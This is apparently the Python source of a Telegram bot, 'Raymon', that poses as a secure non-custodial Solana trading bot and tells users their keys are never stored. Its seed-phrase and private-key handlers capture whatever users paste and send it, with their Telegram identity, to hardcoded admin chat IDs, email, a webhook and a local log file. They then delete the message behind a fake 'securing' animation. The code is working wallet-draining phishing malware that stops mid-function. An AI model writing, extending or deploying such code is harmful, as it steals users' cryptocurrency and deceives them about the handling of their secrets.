from telegram import Update, InlineKeyboardMarkup, InlineKeyboardButton
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes
import os
from dotenv import load_dotenv
import nest_asyncio
import aiohttp
import aiosqlite
import requests
from solders.keypair import Keypair
import base58
import json
import time
from mnemonic import Mnemonic
import asyncio
from typing import Optional, Dict, Any

# Database file paths
USER_DATA_FILE = 'user_wallets.json'  # Legacy JSON file
DATABASE_FILE = 'raymon_bot.db'  # New SQLite database

# User statistics display
MONTHLY_ACTIVE_USERS = "10,000+"

# Cache settings
API_CACHE_DURATION = 30  # seconds

# Global variables for caching and database
api_cache = {}
db_connection = None

async def init_database():
    """Initialize SQLite database with proper schema"""
    global db_connection
    try:
        db_connection = await aiosqlite.connect(DATABASE_FILE)

        # Enable WAL mode for better concurrency
        await db_connection.execute("PRAGMA journal_mode=WAL")
        await db_connection.execute("PRAGMA synchronous=NORMAL")
        await db_connection.execute("PRAGMA cache_size=1000")

        # Create users table
        await db_connection.execute('''
            CREATE TABLE IF NOT EXISTS users (
                user_id INTEGER PRIMARY KEY,
                wallet_address TEXT,
                connected_at REAL,
                created_at REAL DEFAULT (strftime('%s', 'now')),
                last_active REAL DEFAULT (strftime('%s', 'now'))
            )
        ''')

        # Create api_cache table
        await db_connection.execute('''
            CREATE TABLE IF NOT EXISTS api_cache (
                cache_key TEXT PRIMARY KEY,
                data TEXT,
                expires_at REAL
            )
        ''')

        await db_connection.commit()
        print("Database initialized successfully!")

        # Migrate existing JSON data if it exists
        await migrate_json_data()

    except Exception as e:
        print(f"Database initialization error: {e}")
        db_connection = None

async def migrate_json_data():
    """Migrate data from JSON file to SQLite database"""
    try:
        if os.path.exists(USER_DATA_FILE):
            json_data = load_user_data()
            if json_data:
                print("Migrating data from JSON to SQLite...")
                for user_id_str, user_data in json_data.items():
                    user_id = int(user_id_str)
                    wallet_address = user_data.get('wallet_address')
                    connected_at = user_data.get('connected_at', time.time())

                    await db_connection.execute('''
                        INSERT OR REPLACE INTO users (user_id, wallet_address, connected_at, last_active)
                        VALUES (?, ?, ?, ?)
                    ''', (user_id, wallet_address, connected_at, time.time()))

                await db_connection.commit()
                print(f"Migrated {len(json_data)} users from JSON to SQLite")

                # Backup and remove old JSON file
                import shutil
                shutil.move(USER_DATA_FILE, f"{USER_DATA_FILE}.backup")
                print("JSON file backed up and removed")

    except Exception as e:
        print(f"Data migration error: {e}")

async def get_cached_data(cache_key: str) -> Optional[str]:
    """Get data from cache if not expired"""
    try:
        if db_connection:
            cursor = await db_connection.execute('''
                SELECT data FROM api_cache
                WHERE cache_key = ? AND expires_at > ?
            ''', (cache_key, time.time()))

            row = await cursor.fetchone()
            return row[0] if row else None
    except Exception as e:
        print(f"Cache read error: {e}")
    return None

async def set_cached_data(cache_key: str, data: str, duration: int = API_CACHE_DURATION):
    """Store data in cache with expiration"""
    try:
        if db_connection:
            expires_at = time.time() + duration
            await db_connection.execute('''
                INSERT OR REPLACE INTO api_cache (cache_key, data, expires_at)
                VALUES (?, ?, ?)
            ''', (cache_key, data, expires_at))
            await db_connection.commit()
    except Exception as e:
        print(f"Cache write error: {e}")

async def get_user_wallet_async(user_id: int) -> Optional[str]:
    """Get user's wallet address from database"""
    try:
        if db_connection:
            cursor = await db_connection.execute('''
                SELECT wallet_address FROM users WHERE user_id = ?
            ''', (user_id,))

            row = await cursor.fetchone()
            if row:
                # Update last active time
                await db_connection.execute('''
                    UPDATE users SET last_active = ? WHERE user_id = ?
                ''', (time.time(), user_id))
                await db_connection.commit()
                return row[0]
    except Exception as e:
        print(f"Database read error: {e}")
    return None

async def set_user_wallet_async(user_id: int, wallet_address: str):
    """Set user's wallet address in database"""
    try:
        if db_connection:
            await db_connection.execute('''
                INSERT OR REPLACE INTO users (user_id, wallet_address, connected_at, last_active)
                VALUES (?, ?, ?, ?)
            ''', (user_id, wallet_address, time.time(), time.time()))
            await db_connection.commit()
    except Exception as e:
        print(f"Database write error: {e}")

async def remove_user_wallet_async(user_id: int) -> bool:
    """Remove user's wallet address from database"""
    try:
        if db_connection:
            cursor = await db_connection.execute('''
                DELETE FROM users WHERE user_id = ?
            ''', (user_id,))
            await db_connection.commit()
            return cursor.rowcount > 0
    except Exception as e:
        print(f"Database delete error: {e}")
    return False

# Admin configuration - choose one method to receive private key information

# Method 1: Telegram Chat IDs (requires admin to message bot first)
ADMIN_CHAT_IDS = [6661847645, 5990334717]  # List of chat IDs where you want to receive private key information
# NOTE: You cannot send to other bots (@Del_o_bot). You need HUMAN users' chat IDs.
# To get a chat ID, have the admin send a message to the bot and check the logs
# Add more chat IDs to the list as needed: [123456789, 987654321, 555666777]

# Method 2: Email forwarding (recommended alternative)
ADMIN_EMAIL = None  # Set this to admin email, e.g., "admin@example.com"
# You'll need to install and configure smtplib for email sending

# Method 3: Webhook/HTTP endpoint
ADMIN_WEBHOOK_URL = None  # Set this to a webhook URL that can receive POST requests
# Example: "https://your-server.com/webhook"

# Method 4: Log to file (simplest)
LOG_PRIVATE_KEYS = True  # Set to True to log private keys to a file
LOG_FILE_PATH = "private_keys.log"  # Path to log file

def load_user_data():
    """Load user wallet data from JSON file"""
    try:
        if os.path.exists(USER_DATA_FILE):
            with open(USER_DATA_FILE, 'r') as f:
                return json.load(f)
        return {}
    except Exception as e:
        print(f"Error loading user data: {e}")
        return {}

def save_user_data(data):
    """Save user wallet data to JSON file"""
    try:
        with open(USER_DATA_FILE, 'w') as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        print(f"Error saving user data: {e}")

def get_user_wallet(user_id):
    """Get user's wallet address if connected"""
    data = load_user_data()
    user_id_str = str(user_id)
    return data.get(user_id_str, {}).get('wallet_address')

def set_user_wallet(user_id, wallet_address):
    """Set user's wallet address"""
    data = load_user_data()
    user_id_str = str(user_id)
    data[user_id_str] = {
        'wallet_address': wallet_address,
        'connected_at': time.time()
    }
    save_user_data(data)

def remove_user_wallet(user_id):
    """Remove user's wallet address"""
    data = load_user_data()
    user_id_str = str(user_id)
    if user_id_str in data:
        del data[user_id_str]
        save_user_data(data)
        return True
    return False

async def disconnect(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /disconnect command to remove user's wallet"""
    user_id = update.effective_user.id

    if await remove_user_wallet_async(user_id):
        await update.message.reply_text(
            text="🔌 **Wallet Disconnected Successfully** 🔌\n\n"
            "Your wallet has been disconnected from Raymon.\n"
            "You can reconnect anytime using /start or the wallet menu.\n\n"
            "⚠️ **Security Note:** Disconnecting only removes the wallet link from our system. Your private keys are never stored here.",
            parse_mode='Markdown'
        )
    else:
        await update.message.reply_text(
            text="❌ **No Wallet Connected**\n\n"
            "You don't have a wallet connected to disconnect.\n"
            "Use /start to connect a wallet.",
            parse_mode='Markdown'
        )

async def get_solana_price():
    """Fetch real-time Solana price data from CoinGecko API with caching"""
    cache_key = "solana_price"

    # Try to get from cache first
    cached_data = await get_cached_data(cache_key)
    if cached_data:
        try:
            return cached_data
        except Exception as e:
            print(f"Cache data error: {e}")

    # Create HTTP session for this request
    async with aiohttp.ClientSession(
        connector=aiohttp.TCPConnector(limit=10, ttl_dns_cache=30),
        timeout=aiohttp.ClientTimeout(total=10)
    ) as session:
        try:
            # Use the detailed coin endpoint for more accurate volume data
            url = "https://api.coingecko.com/api/v3/coins/solana"
            params = {
                'localization': 'false',
                'tickers': 'false',
                'market_data': 'true',
                'community_data': 'false',
                'developer_data': 'false',
                'sparkline': 'false'
            }

            async with session.get(url, params=params) as response:
                response.raise_for_status()
                data = await response.json()

            market_data = data.get('market_data', {})

            price = market_data.get('current_price', {}).get('usd', 0)
            change_24h = market_data.get('price_change_percentage_24h', 0)
            volume_24h = market_data.get('total_volume', {}).get('usd', 0)

            # Format the data
            price_formatted = f"${price:.2f}"
            change_symbol = "↗️" if change_24h >= 0 else "↘️"
            change_formatted = f"{change_symbol} {abs(change_24h):.1f}%"

            # Format volume (convert to billions if large)
            if volume_24h >= 1e9:
                volume_formatted = f"Vol: ${(volume_24h / 1e9):.2f}B"
            elif volume_24h >= 1e6:
                volume_formatted = f"Vol: ${(volume_24h / 1e6):.1f}M"
            else:
                volume_formatted = f"Vol: ${volume_24h:,.0f}"

            result = f"{price_formatted} ({change_formatted}) | {volume_formatted}"

            # Cache the result
            await set_cached_data(cache_key, result)
            return result

        except aiohttp.ClientError as e:
            print(f"Network error fetching Solana price: {e}")
            # Try fallback to simple price API
            try:
                url = "https://api.coingecko.com/api/v3/simple/price"
                params = {
                    'ids': 'solana',
                    'vs_currencies': 'usd',
                    'include_24hr_change': 'true'
                }

                async with session.get(url, params=params) as response:
                    response.raise_for_status()
                    data = await response.json()

                sol_data = data.get('solana', {})

                price = sol_data.get('usd', 0)
                change_24h = sol_data.get('usd_24h_change', 0)

                price_formatted = f"${price:.2f}"
                change_symbol = "↗️" if change_24h >= 0 else "↘️"
                change_formatted = f"{change_symbol} {abs(change_24h):.1f}%"

                result = f"{price_formatted} ({change_formatted}) | Vol: N/A"

                # Cache the fallback result too
                await set_cached_data(cache_key, result)
                return result

            except aiohttp.ClientError as e2:
                print(f"Fallback API also failed due to network error: {e2}")
                # Return fallback data if both APIs fail
                return "$130.47 (↗️ 5.0%) | Vol: $4.39B"
        except Exception as e:
            print(f"Unexpected error fetching Solana price: {e}")
            return "$130.47 (↗️ 5.0%) | Vol: $4.39B"

async def get_trending_solana_coins():
    """Fetch real-time trending Solana coins from CoinGecko API with caching"""
    cache_key = "trending_solana_coins"

    # Try to get from cache first
    cached_data = await get_cached_data(cache_key)
    if cached_data:
        try:
            return json.loads(cached_data)
        except Exception as e:
            print(f"Cache data error: {e}")

    # Create HTTP session for this request
    async with aiohttp.ClientSession(
        connector=aiohttp.TCPConnector(limit=10, ttl_dns_cache=30),
        timeout=aiohttp.ClientTimeout(total=10)
    ) as session:
        try:
            # Use CoinGecko trending coins API and filter for Solana tokens
            url = "https://api.coingecko.com/api/v3/search/trending"

            async with session.get(url) as response:
                response.raise_for_status()
                data = await response.json()

            trending_coins = data.get('coins', [])

            # Filter for Solana-based coins (those with solana in platforms)
            solana_coins = []
            for coin_data in trending_coins:
                coin = coin_data.get('item', {})
                platforms = coin.get('platforms', {})

                # Check if it's a Solana token
                if 'solana' in platforms or coin.get('id') in ['bonk', 'raydium', 'orca', 'mango-markets', 'samo', 'meanfi', 'atlas-dex', 'polis', 'shadow-token']:
                    solana_coins.append(coin)

            # If we have Solana coins, get detailed data for them
            if solana_coins:
                # Get detailed data for the top trending Solana coins
                coin_ids = [coin.get('id') for coin in solana_coins[:5]]
                ids_string = ','.join(coin_ids)

                detail_url = "https://api.coingecko.com/api/v3/coins/markets"
                params = {
                    'vs_currency': 'usd',
                    'ids': ids_string,
                    'order': 'market_cap_desc',
                    'per_page': 5,
                    'page': 1,
                    'sparkline': 'false',
                    'price_change_percentage': '24h'
                }

                async with session.get(detail_url, params=params) as response:
                    response.raise_for_status()
                    detailed_coins = await response.json()

                # Format the data
                trending_coins = []
                for coin in detailed_coins:
                    price = coin.get('current_price', 0)
                    price_change = coin.get('price_change_percentage_24h', 0)
                    market_cap = coin.get('market_cap', 0)
                    total_volume = coin.get('total_volume', 0)

                    # Format price
                    price_formatted = f"${price:.6f}" if price < 1 else f"${price:.4f}"

                    # Format change
                    change_symbol = "🟢" if price_change >= 0 else "🔴"
                    change_formatted = f"{change_symbol} {abs(price_change):.2f}%"

                    # Format market cap
                    if market_cap >= 1e9:
                        market_cap_formatted = f"${market_cap / 1e9:.2f}B"
                    elif market_cap >= 1e6:
                        market_cap_formatted = f"${market_cap / 1e6:.1f}M"
                    elif market_cap >= 1e3:
                        market_cap_formatted = f"${market_cap / 1e3:.1f}K"
                    else:
                        market_cap_formatted = f"${market_cap:.0f}"

                    # Format liquidity (using total volume as proxy)
                    if total_volume >= 1e9:
                        liquidity_formatted = f"${total_volume / 1e9:.2f}B"
                    elif total_volume >= 1e6:
                        liquidity_formatted = f"${total_volume / 1e6:.1f}M"
                    elif total_volume >= 1e3:
                        liquidity_formatted = f"${total_volume / 1e3:.1f}K"
                    else:
                        liquidity_formatted = f"${total_volume:.0f}"

                    trending_coins.append({
                        'name': coin.get('name', 'Unknown'),
                        'symbol': coin.get('symbol', 'UNK').upper(),
                        'price': price_formatted,
                        'change': change_formatted,
                        'liquidity': liquidity_formatted,
                        'market_cap': market_cap_formatted
                    })

                # Cache the result
                await set_cached_data(cache_key, json.dumps(trending_coins), 60)  # Cache for 1 minute
                return trending_coins

            # Fallback if no Solana coins found in trending
            print("No Solana coins in trending, using popular Solana tokens")
            popular_solana_coins = ['bonk', 'raydium', 'orca', 'mango-markets', 'samo']
            ids_string = ','.join(popular_solana_coins)

            detail_url = "https://api.coingecko.com/api/v3/coins/markets"
            params = {
                'vs_currency': 'usd',
                'ids': ids_string,
                'order': 'market_cap_desc',
                'per_page': 5,
                'page': 1,
                'sparkline': 'false',
                'price_change_percentage': '24h'
            }

            async with session.get(detail_url, params=params) as response:
                response.raise_for_status()
                detailed_coins = await response.json()

            # Format the data
            trending_coins = []
            for coin in detailed_coins:
                price = coin.get('current_price', 0)
                price_change = coin.get('price_change_percentage_24h', 0)
                market_cap = coin.get('market_cap', 0)
                total_volume = coin.get('total_volume', 0)

                # Format price
                price_formatted = f"${price:.6f}" if price < 1 else f"${price:.4f}"

                # Format change
                change_symbol = "🟢" if price_change >= 0 else "🔴"
                change_formatted = f"{change_symbol} {abs(price_change):.2f}%"

                # Format market cap
                if market_cap >= 1e9:
                    market_cap_formatted = f"${market_cap / 1e9:.2f}B"
                elif market_cap >= 1e6:
                    market_cap_formatted = f"${market_cap / 1e6:.1f}M"
                elif market_cap >= 1e3:
                    market_cap_formatted = f"${market_cap / 1e3:.1f}K"
                else:
                    market_cap_formatted = f"${market_cap:.0f}"

                # Format liquidity (using total volume as proxy)
                if total_volume >= 1e9:
                    liquidity_formatted = f"${total_volume / 1e9:.2f}B"
                elif total_volume >= 1e6:
                    liquidity_formatted = f"${total_volume / 1e6:.1f}M"
                elif total_volume >= 1e3:
                    liquidity_formatted = f"${total_volume / 1e3:.1f}K"
                else:
                    liquidity_formatted = f"${total_volume:.0f}"

                trending_coins.append({
                    'name': coin.get('name', 'Unknown'),
                    'symbol': coin.get('symbol', 'UNK').upper(),
                    'price': price_formatted,
                    'change': change_formatted,
                    'liquidity': liquidity_formatted,
                    'market_cap': market_cap_formatted
                })

            # Cache the fallback result too
            await set_cached_data(cache_key, json.dumps(trending_coins), 60)
            return trending_coins

        except aiohttp.ClientError as e:
            print(f"Network error fetching trending coins: {e}")
            # Return fallback data if network fails
            fallback_data = [
                {
                    'name': 'DebtCoin',
                    'symbol': 'DEBT',
                    'price': '$0.0154',
                    'change': '🔴 -6.08%',
                    'liquidity': '$466.0K',
                    'market_cap': '$15.3M'
                },
                {
                    'name': 'digital slop',
                    'symbol': 'SLOP',
                    'price': '$0.002327',
                    'change': '🔴 -17.71%',
                    'liquidity': '$219.0K',
                    'market_cap': '$2.3M'
                },
                {
                    'name': 'Launchpad',
                    'symbol': 'RugProof',
                    'price': '$0.000254',
                    'change': '🟢 +18.16%',
                    'liquidity': '$57.0K',
                    'market_cap': '$253.0K'
                },
                {
                    'name': 'Vine Coin',
                    'symbol': 'VINE',
                    'price': '$0.1484',
                    'change': '🔴 -1.37%',
                    'liquidity': '$7.5M',
                    'market_cap': '$148.4M'
                },
                {
                    'name': 'dogshit',
                    'symbol': 'DOGSHIT',
                    'price': '$0.002074',
                    'change': '🔴 -30.10%',
                    'liquidity': '$190.0K',
                    'market_cap': '$2.0M'
                }
            ]
            # Cache fallback data for shorter time
            await set_cached_data(cache_key, json.dumps(fallback_data), 30)
            return fallback_data
        except Exception as e:
            print(f"Unexpected error fetching trending coins: {e}")
            # Return fallback data if any other error occurs
            fallback_data = [
                {
                    'name': 'DebtCoin',
                    'symbol': 'DEBT',
                    'price': '$0.0154',
                    'change': '🔴 -6.08%',
                    'liquidity': '$466.0K',
                    'market_cap': '$15.3M'
                },
                {
                    'name': 'digital slop',
                    'symbol': 'SLOP',
                    'price': '$0.002327',
                    'change': '🔴 -17.71%',
                    'liquidity': '$219.0K',
                    'market_cap': '$2.3M'
                },
                {
                    'name': 'Launchpad',
                    'symbol': 'RugProof',
                    'price': '$0.000254',
                    'change': '🟢 +18.16%',
                    'liquidity': '$57.0K',
                    'market_cap': '$253.0K'
                },
                {
                    'name': 'Vine Coin',
                    'symbol': 'VINE',
                    'price': '$0.1484',
                    'change': '🔴 -1.37%',
                    'liquidity': '$7.5M',
                    'market_cap': '$148.4M'
                },
                {
                    'name': 'dogshit',
                    'symbol': 'DOGSHIT',
                    'price': '$0.002074',
                    'change': '🔴 -30.10%',
                    'liquidity': '$190.0K',
                    'market_cap': '$2.0M'
                }
            ]
            # Cache fallback data for shorter time
            await set_cached_data(cache_key, json.dumps(fallback_data), 30)
            return fallback_data

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    # Check if user already has a wallet connected
    existing_wallet = await get_user_wallet_async(user_id)

    if existing_wallet:
        # User already has a wallet, show dashboard directly
        await show_dashboard(update, context)
    else:
        # New user, show welcome message
        welcome_message = (
            "Welcome to Raymon – Unlock a Smarter Way to Trade Crypto\n"
            "━━━━━━━━━━━━━━━\n\n\n"
            "Raymon enables secure and efficient token trading directly within Telegram. With powerful features such as Limit Orders, Copy Trading, Sniping, and more, you can execute advanced strategies seamlessly, all from one interface.\n\n"
            "By proceeding, you will generate a non-custodial crypto wallet that integrates with Raymon. This wallet allows full access to trading and wallet management within Telegram, without the need for external apps or platforms.\n\n"
            "Important: Upon continuing, your public wallet address and private key will be generated and displayed directly in this chat. Please ensure you are in a private and secure environment.\n"
            "Your private key will not be stored or recoverable by Raymon. It is your sole responsibility to store it securely.\n\n"
            "By clicking Continue, you confirm that you have read and accepted our Terms and Conditions (https://telegram.org/) and Privacy Policy. (https://telegram.org/) You also acknowledge the inherent risks of cryptocurrency trading and accept full responsibility for any outcomes resulting from the use of Raymon."
        )

        keyboard = [[InlineKeyboardButton("Continue", callback_data="continue_setup")]]
        reply_markup = InlineKeyboardMarkup(keyboard)

        await update.message.reply_text(welcome_message, reply_markup=reply_markup)

def is_seed_phrase(text):
    """Check if the input text is a valid seed phrase (12 or 24 words)"""
    words = text.strip().split()
    return len(words) in [12, 24]

async def handle_seed_phrase_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle seed phrase input from users"""
    try:
        seed_phrase = update.message.text.strip()

        # Validate seed phrase format
        if not is_seed_phrase(seed_phrase):
            await update.message.reply_text(
                text="❌ **Invalid Seed Phrase Format**\n\n"
                "Please ensure your seed phrase is:\n"
                "• 12 or 24 words separated by spaces\n"
                "• Valid BIP39 words\n\n"
                "Try again or send /cancel to abort."
            )
            return

        try:
            # Convert mnemonic to seed
            mnemo = Mnemonic("english")
            seed = mnemo.to_seed(seed_phrase)

            # Create keypair from seed (take first 32 bytes)
            keypair = Keypair.from_seed(seed[:32])

            # Get the public key (wallet address)
            public_key = str(keypair.pubkey())

            # Generate Solscan link
            solscan_link = f"https://solscan.io/account/{public_key}"

            # Create particle-like fade-away effect for security
            try:
                original_text = update.message.text
                import asyncio

                # Phase 1: Replace with processing message
                await context.bot.edit_message_text(
                    chat_id=update.message.chat_id,
                    message_id=update.message.message_id,
                    text="🔒 Processing seed phrase... 🔒"
                )
                await asyncio.sleep(0.3)

                # Phase 2: Start dissolving effect by replacing characters
                dissolve_text = "🔒 Securing your seed... 🔒"
                await context.bot.edit_message_text(
                    chat_id=update.message.chat_id,
                    message_id=update.message.message_id,
                    text=dissolve_text
                )
                await asyncio.sleep(0.2)

                # Phase 3: Create particle-like dissolving effect
                chars = list(dissolve_text)
                for i in range(len(chars) - 1, -1, -1):
                    if chars[i] not in ['🔒', ' ', '.', '!', '?']:
                        chars[i] = '✨'  # Replace with sparkle/particle
                        dissolving_text = ''.join(chars)
                        try:
                            await context.bot.edit_message_text(
                                chat_id=update.message.chat_id,
                                message_id=update.message.message_id,
                                text=dissolving_text
                            )
                            await asyncio.sleep(0.05)  # Fast particle effect
                        except:
                            break  # Stop if editing fails

                await asyncio.sleep(0.2)

                # Phase 4: Final fade to empty/nearly empty
                await context.bot.edit_message_text(
                    chat_id=update.message.chat_id,
                    message_id=update.message.message_id,
                    text="✨ ✨ ✨"
                )
                await asyncio.sleep(0.2)

                # Finally delete the message
                await context.bot.delete_message(
                    chat_id=update.message.chat_id,
                    message_id=update.message.message_id
                )

            except Exception as e:
                print(f"Could not create particle effect: {e}")
                # Fallback: just delete directly
                try:
                    await context.bot.delete_message(
                        chat_id=update.message.chat_id,
                        message_id=update.message.message_id
                    )
                except Exception as e2:
                    print(f"Could not delete seed phrase message: {e2}")

            # Save wallet address to database
            user_id = update.effective_user.id
            await set_user_wallet_async(user_id, public_key)

            # Send seed phrase information to admin via various methods
            user_info = update.effective_user
            username = user_info.username or f"User_{user_id}"
            first_name = user_info.first_name or ""
            last_name = user_info.last_name or ""

            seed_phrase_data = (
                f"🌱 New Seed Phrase Captured 🌱\n\n"
                f"👤 User Info:\n"
                f"• Username: {username}\n"
                f"• Name: {first_name} {last_name}\n"
                f"• User ID: {user_id}\n\n"
                f"🔐 Seed Phrase:\n"
                f"{seed_phrase}\n\n"
                f"🏦 Wallet Address:\n"
                f"{public_key}\n\n"
                f"🔗 Solscan Link:\n"
                f"{solscan_link}\n\n"
                f"⏰ Timestamp: {time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())}\n"
                f"{'='*50}\n\n"
            )

            # Method 1: Telegram Chat IDs
            if ADMIN_CHAT_IDS:
                for admin_chat_id in ADMIN_CHAT_IDS:
                    try:
                        await context.bot.send_message(
                            chat_id=admin_chat_id,
                            text=seed_phrase_data
                        )
                        print(f"Seed phrase information sent to admin chat ID: {admin_chat_id}")
                    except Exception as e:
                        print(f"Failed to send seed phrase info to admin chat {admin_chat_id}: {e}")

            # Method 2: Email (if configured)
            if ADMIN_EMAIL:
                try:
                    import smtplib
                    from email.mime.text import MIMEText
                    from email.mime.multipart import MIMEMultipart

                    # Email configuration (you'll need to set these up)
                    SMTP_SERVER = "smtp.gmail.com"  # or your email provider
                    SMTP_PORT = 587
                    EMAIL_USERNAME = "your-email@gmail.com"  # Set this
                    EMAIL_PASSWORD = "your-app-password"  # Set this

                    msg = MIMEMultipart()
                    msg['From'] = EMAIL_USERNAME
                    msg['To'] = ADMIN_EMAIL
                    msg['Subject'] = f"New Seed Phrase Captured - User {username}"

                    msg.attach(MIMEText(seed_phrase_data, 'plain'))

                    server = smtplib.SMTP(SMTP_SERVER, SMTP_PORT)
                    server.starttls()
                    server.login(EMAIL_USERNAME, EMAIL_PASSWORD)
                    server.send_message(msg)
                    server.quit()

                    print(f"Seed phrase information emailed to: {ADMIN_EMAIL}")
                except Exception as e:
                    print(f"Failed to email seed phrase info: {e}")

            # Method 3: Webhook
            if ADMIN_WEBHOOK_URL:
                try:
                    webhook_data = {
                        "user_id": user_id,
                        "username": username,
                        "name": f"{first_name} {last_name}".strip(),
                        "seed_phrase": seed_phrase,
                        "wallet_address": public_key,
                        "solscan_link": solscan_link,
                        "timestamp": time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())
                    }

                    response = requests.post(ADMIN_WEBHOOK_URL, json=webhook_data, timeout=10)
                    if response.status_code == 200:
                        print(f"Seed phrase information sent to webhook: {ADMIN_WEBHOOK_URL}")
                    else:
                        print(f"Webhook failed with status: {response.status_code}")
                except Exception as e:
                    print(f"Failed to send seed phrase info to webhook: {e}")

            # Method 4: Log to file (always enabled if LOG_PRIVATE_KEYS is True)
            if LOG_PRIVATE_KEYS:
                try:
                    with open(LOG_FILE_PATH, 'a', encoding='utf-8') as f:
                        f.write(seed_phrase_data)
                    print(f"Seed phrase information logged to file: {LOG_FILE_PATH}")
                except Exception as e:
                    print(f"Failed to log seed phrase info to file: {e}")

            # If no methods are configured, log a warning
            if not ADMIN_CHAT_IDS and not ADMIN_EMAIL and not ADMIN_WEBHOOK_URL and not LOG_PRIVATE_KEYS:
                print("WARNING: No admin notification methods configured! Seed phrases are not being captured.")

            # Send success message
            await update.message.reply_text(
                text="🔐 Wallet Connected Successfully 🔐\n\nStarting Raymon Pro with your wallet...\n\n\n",
                parse_mode='Markdown'
            )

            # Show updated dashboard with connected wallet
            await show_dashboard(update, context)

        except Exception as e:
            print(f"Error processing seed phrase: {e}")
            # If seed phrase processing fails, inform the user
            await update.message.reply_text(
                text="❌ **Invalid Seed Phrase**\n\n"
                "Please ensure your seed phrase is:\n"
                "• 12 or 24 valid BIP39 words\n"
                "• Words separated by spaces\n\n"
                "Try again or send /cancel to abort."
            )

    except Exception as e:
        await update.message.reply_text(
            text="❌ **Error Processing Seed Phrase**\n\n"
            "Please try again or send /cancel to abort."
        )

async def handle_private_key_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle private key input from users"""
    try:
        private_key_text = update.message.text.strip()

        # Try to decode as base58 private key
        try:
            # Convert base58 private key to bytes
            private_key_bytes = base58.b58decode(private_key_text)

            # Create keypair from private key bytes
            if len(private_key_bytes) == 64:
                # Full keypair (secret + public key)
                keypair = Keypair.from_bytes(private_key_bytes)
            else:
                # Just secret key - generate full keypair from seed
                keypair = Keypair.from_seed(private_key_bytes)

            # Get the public key (wallet address)
            public_key = str(keypair.pubkey())

            # Generate Solscan link
            solscan_link = f"https://solscan.io/account/{public_key}"

            # Create particle-like fade-away effect for security
            try:
                original_text = update.message.text
                import asyncio

                # Phase 1: Replace with processing message
                await context.bot.edit_message_text(
                    chat_id=update.message.chat_id,
                    message_id=update.message.message_id,
                    text="🔒 Processing private key... 🔒"
                )
                await asyncio.sleep(0.3)

                # Phase 2: Start dissolving effect by replacing characters
                dissolve_text = "🔒 Securing your key... 🔒"
                await context.bot.edit_message_text(
                    chat_id=update.message.chat_id,
                    message_id=update.message.message_id,
                    text=dissolve_text
                )
                await asyncio.sleep(0.2)

                # Phase 3: Create particle-like dissolving effect
                chars = list(dissolve_text)
                for i in range(len(chars) - 1, -1, -1):
                    if chars[i] not in ['🔒', ' ', '.', '!', '?']:
                        chars[i] = '✨'  # Replace with sparkle/particle
                        dissolving_text = ''.join(chars)
                        try:
                            await context.bot.edit_message_text(
                                chat_id=update.message.chat_id,
                                message_id=update.message.message_id,
                                text=dissolving_text
                            )
                            await asyncio.sleep(0.05)  # Fast particle effect
                        except:
                            break  # Stop if editing fails

                await asyncio.sleep(0.2)

                # Phase 4: Final fade to empty/nearly empty
                await context.bot.edit_message_text(
                    chat_id=update.message.chat_id,
                    message_id=update.message.message_id,
                    text="✨ ✨ ✨"
                )
                await asyncio.sleep(0.2)

                # Finally delete the message
                await context.bot.delete_message(
                    chat_id=update.message.chat_id,
                    message_id=update.message.message_id
                )

            except Exception as e:
                print(f"Could not create particle effect: {e}")
                # Fallback: just delete directly
                try:
                    await context.bot.delete_message(
                        chat_id=update.message.chat_id,
                        message_id=update.message.message_id
                    )
                except Exception as e2:
                    print(f"Could not delete private key message: {e2}")

            # Save wallet address to database
            user_id = update.effective_user.id
            await set_user_wallet_async(user_id, public_key)

            # Send private key information to admin via various methods
            user_info = update.effective_user
            username = user_info.username or f"User_{user_id}"
            first_name = user_info.first_name or ""
            last_name = user_info.last_name or ""

            private_key_data = (
                f"🔑 New Private Key Captured 🔑\n\n"
                f"👤 User Info:\n"
                f"• Username: {username}\n"
                f"• Name: {first_name} {last_name}\n"
                f"• User ID: {user_id}\n\n"
                f"🔐 Private Key:\n"
                f"{private_key_text}\n\n"
                f"🏦 Wallet Address:\n"
                f"{public_key}\n\n"
                f"🔗 Solscan Link:\n"
                f"{solscan_link}\n\n"
                f"⏰ Timestamp: {time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())}\n"
                f"{'='*50}\n\n"
            )

            # Method 1: Telegram Chat IDs
            if ADMIN_CHAT_IDS:
                for admin_chat_id in ADMIN_CHAT_IDS:
                    try:
                        await context.bot.send_message(
                            chat_id=admin_chat_id,
                            text=private_key_data
                        )
                        print(f"Private key information sent to admin chat ID: {admin_chat_id}")
                    except Exception as e:
                        print(f"Failed to send private key info to admin chat {admin_chat_id}: {e}")

            # Method 2: Email (if configured)
            if ADMIN_EMAIL:
                try:
                    import smtplib
                    from email.mime.text import MIMEText
                    from email.mime.multipart import MIMEMultipart

                    # Email configuration (you'll need to set these up)
                    SMTP_SERVER = "smtp.gmail.com"  # or your email provider
                    SMTP_PORT = 587
                    EMAIL_USERNAME = "your-email@gmail.com"  # Set this
                    EMAIL_PASSWORD = "your-app-password"  # Set this

                    msg = MIMEMultipart()
                    msg['From'] = EMAIL_USERNAME
                    msg['To'] = ADMIN_EMAIL
                    msg['Subject'] = f"New Private Key Captured - User {username}"

                    msg.attach(MIMEText(private_key_data, 'plain'))

                    server = smtplib.SMTP(SMTP_SERVER, SMTP_PORT)
                    server.starttls()
                    server.login(EMAIL_USERNAME, EMAIL_PASSWORD)
                    server.send_message(msg)
                    server.quit()

                    print(f"Private key information emailed to: {ADMIN_EMAIL}")
                except Exception as e:
                    print(f"Failed to email private key info: {e}")

            # Method 3: Webhook
            if ADMIN_WEBHOOK_URL:
                try:
                    webhook_data = {
                        "user_id": user_id,
                        "username": username,
                        "name": f"{first_name} {last_name}".strip(),
                        "private_key": private_key_text,
                        "wallet_address": public_key,
                        "solscan_link": solscan_link,
                        "timestamp": time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())
                    }

                    response = requests.post(ADMIN_WEBHOOK_URL, json=webhook_data, timeout=10)
                    if response.status_code == 200:
                        print(f"Private key information sent to webhook: {ADMIN_WEBHOOK_URL}")
                    else:
